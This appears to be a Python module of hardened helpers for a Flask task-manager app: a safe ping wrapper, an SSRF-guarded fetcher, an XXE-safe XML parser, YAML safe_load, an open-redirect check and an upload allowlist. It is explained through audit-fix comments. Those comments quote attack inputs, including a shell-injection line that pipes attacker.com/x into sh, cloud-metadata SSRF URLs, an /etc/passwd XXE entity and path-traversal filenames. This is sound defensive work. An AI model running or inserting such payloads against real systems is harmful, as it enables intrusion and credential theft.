import ipaddress
import os
import re
import socket
import subprocess
from urllib.parse import urlparse, urljoin

import requests
import yaml
from lxml import etree
from flask import request


# ─── SECURITY: Shell Command Execution ───────────────────────────────────────
#
# [C-03 FIX] The previous implementation was:
#
#     subprocess.run('ping -c 1 ' + hostname, shell=True, ...)
#
# Two independent flaws compound here. First, `shell=True` hands the whole
# string to /bin/sh -c, which means every shell metacharacter in `hostname`
# is live — `;`, `|`, `&&`, `$()`, backticks, redirects, all of it. Second,
# plain string concatenation means there is no boundary between the fixed
# command and the attacker-controlled hostname. A payload like
# `127.0.0.1; curl attacker.com/x | sh` runs an arbitrary second command with
# the privileges of the Flask worker process.
#
# The fix has three layers, each sufficient on its own, applied together for
# defense in depth:
#
#   1. Input allowlist. RFC 1123 hostnames and dotted/colon IP literals are
#      the only things a ping target can legitimately be. The regex below
#      permits exactly [A-Za-z0-9.:-] and nothing else — no character that
#      has meaning to a shell survives this filter.
#
#   2. No shell. Passing a *list* to subprocess.run invokes execve directly;
#      there is no shell to interpret metacharacters even if one slipped
#      past layer 1.
#
#   3. Argument terminator. The `--` tells ping to stop option parsing, so
#      a hostname like `-f` cannot be misread as a flag (argument-injection
#      hardening, distinct from command injection).
#
# A validation failure raises ValueError; the route handler catches it and
# returns 400 without ever spawning a process.
#
_HOSTNAME_RE = re.compile(r'^[A-Za-z0-9.:-]{1,253}$')


def ping_host(hostname):
    if not isinstance(hostname, str) or not _HOSTNAME_RE.fullmatch(hostname):
        raise ValueError("invalid hostname")
    result = subprocess.run(
        ['ping', '-c', '1', '--', hostname],
        capture_output=True,
        text=True,
        timeout=5,
    )
    return result.stdout


# ─── SECURITY: Server-Side Request Forgery ───────────────────────────────────
#
# [H-04 FIX] The previous fetch_url() was `requests.get(url)` with zero
# validation. The server would fetch any URL on the caller's behalf from
# *inside* the network trust boundary and return 5KB of the body. That is
# a textbook SSRF primitive:
#
#   http://169.254.169.254/latest/meta-data/iam/security-credentials/
#     → AWS temporary credentials → full cloud-account pivot
#   http://localhost:6379/         → Redis (often unauth on loopback)
#   http://10.0.0.5:8080/admin     → internal admin panels
#
# SSRF defense must be layered because every individual check has a bypass:
#
#   1. Scheme allowlist. Only http/https. Rejects file://, gopher://,
#      ftp://, dict:// — several of which have request-smuggling history.
#
#   2. Hostname allowlist. This is the primary control. A denylist ("block
#      169.254.*, 10.*, ...") fails open on obscure encodings (decimal IP
#      2852039166 == 169.254.169.254, IPv6-mapped ::ffff:169.254.169.254,
#      DNS names pointing at private IPs). An allowlist fails closed.
#      Populate FETCH_URL_ALLOWED_HOSTS via env with the specific external
#      partners this feature needs to reach.
#
#   3. Resolve-and-check. Even an allowlisted hostname can be repointed at
#      a private IP (DNS rebinding, compromised partner DNS). We resolve
#      first and reject private/loopback/link-local/reserved ranges.
#      NOTE: this does NOT fully defeat rebinding — a malicious resolver
#      can answer differently on the check vs. the connect. Full protection
#      requires pinning the resolved IP into the request (custom transport
#      adapter) or an egress proxy. This check raises the bar; it is not a
#      complete boundary.
#
#   4. No redirects. A whitelisted host could 302 to an internal address
#      and requests.get would follow it by default. We disable following.
#
# A validation failure raises ValueError; the caller returns 400.
#
def _build_fetch_allowlist():
    raw = os.environ.get('TASKMANAGER_FETCH_ALLOWED_HOSTS', '')
    return frozenset(h.strip().lower() for h in raw.split(',') if h.strip())


FETCH_URL_ALLOWED_HOSTS = _build_fetch_allowlist()


def _validate_fetch_target(url):
    parsed = urlparse(url)

    if parsed.scheme not in ('http', 'https'):
        raise ValueError(f"scheme {parsed.scheme!r} not permitted")

    host = (parsed.hostname or '').lower()
    if not host:
        raise ValueError("URL has no hostname")
    if host not in FETCH_URL_ALLOWED_HOSTS:
        raise ValueError(f"host {host!r} not in allowlist")

    # Layer 3: resolve and range-check. getaddrinfo handles IPv4+IPv6.
    try:
        addrinfo = socket.getaddrinfo(host, None)
    except socket.gaierror as e:
        raise ValueError(f"DNS resolution failed: {e}")

    for family, _, _, _, sockaddr in addrinfo:
        ip = ipaddress.ip_address(sockaddr[0])
        if (ip.is_private or ip.is_loopback or ip.is_link_local
                or ip.is_reserved or ip.is_multicast or ip.is_unspecified):
            raise ValueError(f"host resolves to non-public address {ip}")

    return parsed


def fetch_url(url):
    _validate_fetch_target(url)
    # allow_redirects=False: a whitelisted host must not be able to bounce
    # us to an internal one via 3xx.
    response = requests.get(url, timeout=10, allow_redirects=False)
    return {
        'status': response.status_code,
        'headers': dict(response.headers),
        'body': response.text[:5000],
    }


# ─── SECURITY: XML External Entity Injection ─────────────────────────────────
#
# [H-03 FIX] The previous parser was configured with resolve_entities=True,
# which tells lxml to fetch and expand external entities declared in a
# DOCTYPE. An attacker submits:
#
#   <!DOCTYPE x [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
#   <tasks><task><title>&xxe;</title>...</task></tasks>
#
# and the contents of /etc/passwd land in the task title. Swap file:// for
# http://169.254.169.254/... and it is SSRF. Swap for a recursive entity
# and it is a billion-laughs DoS.
#
# The fix disables every DTD-related feature. resolve_entities=False alone
# is insufficient in older lxml — we also set no_network and refuse to load
# the DTD at all. huge_tree=False caps node count to block entity-expansion
# bombs that do not rely on external fetches.
#
def parse_xml_import(xml_string):
    parser = etree.XMLParser(
        resolve_entities=False,   # no &entity; expansion
        no_network=True,          # no http:// SYSTEM fetches
        load_dtd=False,           # ignore <!DOCTYPE> entirely
        dtd_validation=False,
        huge_tree=False,          # cap node/depth — blocks expansion bombs
    )
    tree = etree.fromstring(xml_string.encode(), parser)

    items = []
    for element in tree.iter('task'):
        item = {
            'title': element.findtext('title', ''),
            'description': element.findtext('description', ''),
            'priority': element.findtext('priority', 'medium'),
            'status': element.findtext('status', 'open'),
        }
        items.append(item)
    return items


# ─── SECURITY: YAML Deserialization ──────────────────────────────────────────
#
# [H-09 FIX] yaml.load with FullLoader processes Python-specific tags like
# !!python/object/new. In PyYAML < 5.4 that was direct RCE (CVE-2020-1747,
# CVE-2020-14343). PyYAML 6.0.1 (pinned here) patched the known gadgets, so
# this is not a confirmed RCE *today* — but FullLoader still instantiates
# arbitrary Python objects, the attack surface stays open for future gadget
# discovery, and there is simply no reason for a "config loader" to accept
# anything beyond plain scalars/lists/dicts.
#
# safe_load constructs only {dict, list, str, int, float, bool, None}. Any
# document using !!python/* tags raises ConstructorError instead of
# instantiating. One-identifier change, no downside.
#
def load_yaml_config(yaml_string):
    return yaml.safe_load(yaml_string)


# ─── SECURITY: Open-Redirect Guard ───────────────────────────────────────────
#
# [H-08 FIX] Helper for the /auth/callback route. The old handler was
# `redirect(request.args.get('next'))` — a link to
#
#   https://tasks.company.com/auth/callback?next=https://evil.com/fake-login
#
# passes hover-inspection (real domain), passes corporate link filters, and
# lands the user on an attacker-controlled clone of the login page.
#
# The only safe redirect targets are same-origin. We check by resolving the
# candidate against the current request's host_url — that correctly handles
# relative paths (`/tasks` → same origin), protocol-relative URLs
# (`//evil.com` → different netloc, rejected), and `javascript:` (scheme
# mismatch, rejected). We also reject backslash variants which some
# browsers normalise to forward slashes.
#
_REDIRECT_CONTROL_CHARS = tuple(chr(c) for c in range(0x00, 0x20)) + ('\x7f',)


def is_safe_redirect_target(target):
    if not target or not isinstance(target, str):
        return False

    # Browsers strip leading/trailing whitespace before parsing; urlparse
    # does not. ` //evil.com` → urlparse sees a relative path, browser sees
    # protocol-relative. Strip first so both agree.
    target = target.strip()
    if not target:
        return False

    # Control characters (tab, CR, LF, NUL) inside a URL are stripped by
    # browsers per the WHATWG URL spec, which can turn `/\t/evil.com` into
    # `//evil.com` after normalization. Refuse any control char.
    if any(c in target for c in _REDIRECT_CONTROL_CHARS):
        return False

    # Backslash → forward slash in some browsers. `/\evil.com` → `//evil.com`.
    if '\\' in target:
        return False

    # Multiple leading slashes. `//x` is protocol-relative (correctly caught
    # by the netloc check below), but `///x` and beyond confuse urlparse —
    # it sees empty netloc + path `/x`, which urljoin resolves as same-origin.
    # Browsers disagree. The simplest correct rule: a safe relative path
    # starts with exactly one slash.
    if target.startswith('//'):
        return False

    ref = urlparse(request.host_url)
    test = urlparse(urljoin(request.host_url, target))
    return test.scheme in ('http', 'https') and ref.netloc == test.netloc


def get_client_ip():
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0].strip()
    return request.remote_addr


def generate_report(tasks, format_type='text'):
    if format_type == 'text':
        lines = []
        for t in tasks:
            lines.append(f"[{t.status}] {t.title} (Priority: {t.priority})")
        return '\n'.join(lines)
    return str(tasks)


# ─── SECURITY: Upload Filename Validation ────────────────────────────────────
#
# [H-02 FIX] The previous implementation was `return '.' in filename`. That
# accepts literally any file with a dot anywhere — `shell.php`, `x.py`,
# `../../config.py`, `.bashrc`. Combined with the upload handler saving
# the RAW client filename (no secure_filename, no path stripping), an
# attacker could:
#
#   filename=../templates/profile.html  → overwrite a Jinja template
#                                         → SSTI on next render → RCE
#   filename=../app.py                  → overwrite source (debug mode
#                                         auto-reloads → instant RCE)
#
# The fix has two halves. Here we provide a real extension allowlist.
# The upload route pairs this with werkzeug.secure_filename() to strip
# path components, and generates a server-side UUID filename so the
# client never controls the on-disk name at all.
#
ALLOWED_UPLOAD_EXTENSIONS = frozenset({
    'png', 'jpg', 'jpeg', 'gif', 'pdf', 'txt', 'doc', 'docx',
    'xls', 'xlsx', 'csv',
})


def allowed_file(filename):
    if not filename or '.' not in filename:
        return False
    ext = filename.rsplit('.', 1)[1].lower()
    return ext in ALLOWED_UPLOAD_EXTENSIONS
